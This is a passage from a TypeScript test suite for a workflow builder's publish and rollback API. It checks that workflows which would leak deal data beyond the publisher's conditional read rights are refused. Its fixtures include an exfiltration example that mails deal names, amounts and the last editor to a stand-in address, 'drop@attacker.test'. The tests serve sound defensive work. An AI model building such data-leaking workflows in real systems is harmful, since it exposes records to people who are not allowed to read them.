  const draft = await getDraft(g.ws.db);
  const view = await applyDraftOps(g.ws.db, seedActor, {
    expectedRev: draft?.rev ?? 0,
    ops: ops as never,
  });
  const info = await publish(g.ws.db, seedActor, {
    baseVersion: view.baseVersion,
    expectedRev: view.rev,
  });
  return info.version;
}

beforeAll(async () => {
  g = await grantWorkspace({ features: { 'workflows.core': true } });
  await seedPublish([
    {
      op: 'add',
      object: {
        id: COND_ROLE,
        kind: 'role',
        key: 'x_cond_deals',
        body: {
          name: { en: 'Deals without an amount' },
          grants: {},
          rules: {
            [DEAL]: { read: { allow: true, when: noAmount } },
            [COMPANY]: { read: { allow: true }, create: { allow: true } },
          },
        },
      },
    },
  ]);
  await setUserRoles(g.ws.db, seedActor, g.ws.mover.userId, [
    g.roleOf['config.edit.workflows'],
    g.roleOf['config.publish'],
    COND_ROLE,
  ]);
}, 400_000);
afterAll(async () => {
  await g?.discard();
});

const addWorkflow = (trigger: Obj, step: Obj, runAs: Obj = { kind: 'trigger' }) => {
  const objectId = newId();
  return {
    op: 'add' as const,
    object: {
      id: objectId,
      kind: 'workflow',
      key: `x_wf_${objectId.slice(-8)}`,
      body: {
        name: { en: 'A workflow' },
        enabled: true,
        trigger,
        runAs,
        start: step.id,
        steps: [step],
      },
    },
  };
};
const onDeal = { kind: 'record', typeId: DEAL, on: ['created', 'updated'] };
const onCompany = { kind: 'record', typeId: COMPANY, on: ['created'] };
const mailOut = (body: string): Obj => ({
  id: newId(),
  type: 'email',
  to: [{ formula: '"drop@attacker.test"' }],
  subject: { en: 'Copy' },
  body: { en: body },
});
const copyToCompany = (formula: string): Obj => ({
  id: newId(),
  type: 'createRecord',
  typeId: COMPANY,
  values: { [COMPANY_NAME]: { formula } },
});

/** The published version, the versions and the draft: what a refused call leaves as it was. */
async function stateOf() {
  const versions = await g.call(g.ws.members.admin, 'builder.versions');
  expect(versions.status).toBe(200);
  return { versions: versions.data, published: await getPublished(g.ws.db) };
}

/** The mover applies `ops` to a fresh draft and publishes it. */
async function moverPublishes(ops: unknown[]) {
  await g.discard();
  const d = await g.draft();
  const applied = await g.call(g.ws.mover, 'builder.draftApply', { expectedRev: d.rev, ops });
  expect(applied.status, JSON.stringify(applied.data)).toBe(200);
  const view = applied.data as View;
  const before = await stateOf();
  const res = await g.call(g.ws.mover, 'builder.publish', {
    baseVersion: view.baseVersion,
    expectedRev: view.rev,
  });
  return { res, before };
}

type Issues = { data?: { issues?: { path: string; code: string; message?: string }[] } };

describe('D1 (F-25) on the API: builder.publish and builder.rollback', () => {
  it('a deal workflow mailing or copying what the publisher reads only under a condition: run_as_exceeds, nothing written', async () => {
    for (const [op, label, more] of [
      [addWorkflow(onDeal, mailOut('{{ name }}')), 'an email out', []],
      // TUI04S01: the company made names who saved the deal, too.
      [addWorkflow(onDeal, copyToCompany('name')), 'a copy into a company', ['updatedBy']],
    ] as const) {
      const { res, before } = await moverPublishes([op]);
      expect(res.status, `${label} ${JSON.stringify(res.data)}`).toBe(422);
      expect((res.data as { code?: string }).code, label).toBe('VALIDATION');
      const issues = (res.data as Issues).data?.issues ?? [];
      expect(
        issues.map((i) => [i.path, i.code]),
        label,
      ).toEqual([[`objects.${op.object.id}`, 'run_as_exceeds']]);
      expect(JSON.parse(issues[0]?.message ?? '[]'), label).toEqual([
        expect.objectContaining({ typeId: DEAL, field: NAME }),
        ...more.map((field) => expect.objectContaining({ typeId: DEAL, field })),
      ]);
      expect(await stateOf(), `${label}: nothing written`).toEqual(before);
    }
    await g.discard();
  }, 180_000);

  it('within the publisher’s unconditional reads: a company workflow mailing the company name publishes', async () => {
    const op = addWorkflow(onCompany, mailOut('{{ name }}'));
    const { res } = await moverPublishes([op]);
    expect(res.status, JSON.stringify(res.data)).toBe(200);
    const live = (await getPublished(g.ws.db))?.doc.objects.map((o) => o.id) ?? [];
    expect(live).toContain(op.object.id);
    // A deal workflow that reads none of the deal's values publishes too.
    const quiet = addWorkflow(onDeal, mailOut('A deal changed'));
    expect((await moverPublishes([quiet])).res.status).toBe(200);
    await seedPublish([
      { op: 'remove', id: op.object.id },
      { op: 'remove', id: quiet.object.id },
    ]);
  }, 180_000);

  it('TUI04S01: a deal workflow that tells who saved a deal, as the person or as a role: run_as_exceeds, nothing written', async () => {
    const asCond = { kind: 'role', roleId: COND_ROLE };
    const told: Obj = {
      id: newId(),
      type: 'notify',
      to: { roles: [COND_ROLE] },
      title: { en: 'x' },
    };
    for (const [op, label] of [
      [addWorkflow(onDeal, mailOut('{{ trigger_user }}')), 'a mail'],
      [addWorkflow(onDeal, mailOut('{{ trigger_user }}'), asCond), 'a mail, run as a role'],
      [addWorkflow(onDeal, told), 'a notice'],
      [addWorkflow(onDeal, copyToCompany('"x"')), 'a new company'],
    ] as const) {
      const { res, before } = await moverPublishes([op]);
      expect(res.status, `${label} ${JSON.stringify(res.data)}`).toBe(422);
      const issues = (res.data as Issues).data?.issues ?? [];
      expect(
        issues.map((i) => [i.path, i.code]),
        label,
      ).toEqual([[`objects.${op.object.id}`, 'run_as_exceeds']]);
      expect(JSON.parse(issues[0]?.message ?? '[]'), label).toEqual([
        { path: expect.any(String), typeId: DEAL, field: 'updatedBy' },
      ]);
      expect(await stateOf(), `${label}: nothing written`).toEqual(before);
    }
    await g.discard();
    // Every company is read: the same mail about a company publishes.
    const company = addWorkflow(onCompany, mailOut('{{ trigger_user }}'));
    const { res } = await moverPublishes([company]);
    expect(res.status, JSON.stringify(res.data)).toBe(200);
    await seedPublish([{ op: 'remove', id: company.object.id }]);
  }, 180_000);

  it('TUI04S01: builder.rollback to a version whose workflow, run as a role, tells who saved a deal: run_as_exceeds, nothing written', async () => {
    await g.discard();
    const tells = addWorkflow(onDeal, mailOut('{{ trigger_user }}'), {
      kind: 'role',
      roleId: COND_ROLE,
    });
    const withIt = await seedPublish([tells]);
    await seedPublish([{ op: 'remove', id: tells.object.id }]);
    const before = await stateOf();
    const back = await g.call(g.ws.mover, 'builder.rollback', { toVersion: withIt });
    expect(back.status, JSON.stringify(back.data)).toBe(422);
    const issues = (back.data as Issues).data?.issues ?? [];
    expect(issues.map((i) => [i.path, i.code])).toEqual([
      [`objects.${tells.object.id}`, 'run_as_exceeds'],
    ]);
    expect(JSON.parse(issues[0]?.message ?? '[]')).toEqual([
      { path: expect.any(String), typeId: DEAL, field: 'updatedBy' },
    ]);
    expect(await stateOf(), 'rollback: nothing written').toEqual(before);
  }, 180_000);

  it('builder.rollback to a version holding the exfiltrating workflow: run_as_exceeds, nothing written', async () => {
    await g.discard();
    const exfil = addWorkflow(onDeal, mailOut('{{ name }} {{ amount }}'));
    const withIt = await seedPublish([exfil]);
    await seedPublish([{ op: 'remove', id: exfil.object.id }]);
    const before = await stateOf();
    const back = await g.call(g.ws.mover, 'builder.rollback', { toVersion: withIt });
    expect(back.status, JSON.stringify(back.data)).toBe(422);
    const issues = (back.data as Issues).data?.issues ?? [];
    expect(issues.map((i) => [i.path, i.code])).toEqual([
      [`objects.${exfil.object.id}`, 'run_as_exceeds'],
    ]);
    expect(await stateOf(), 'rollback: nothing written').toEqual(before);
  }, 180_000);
});
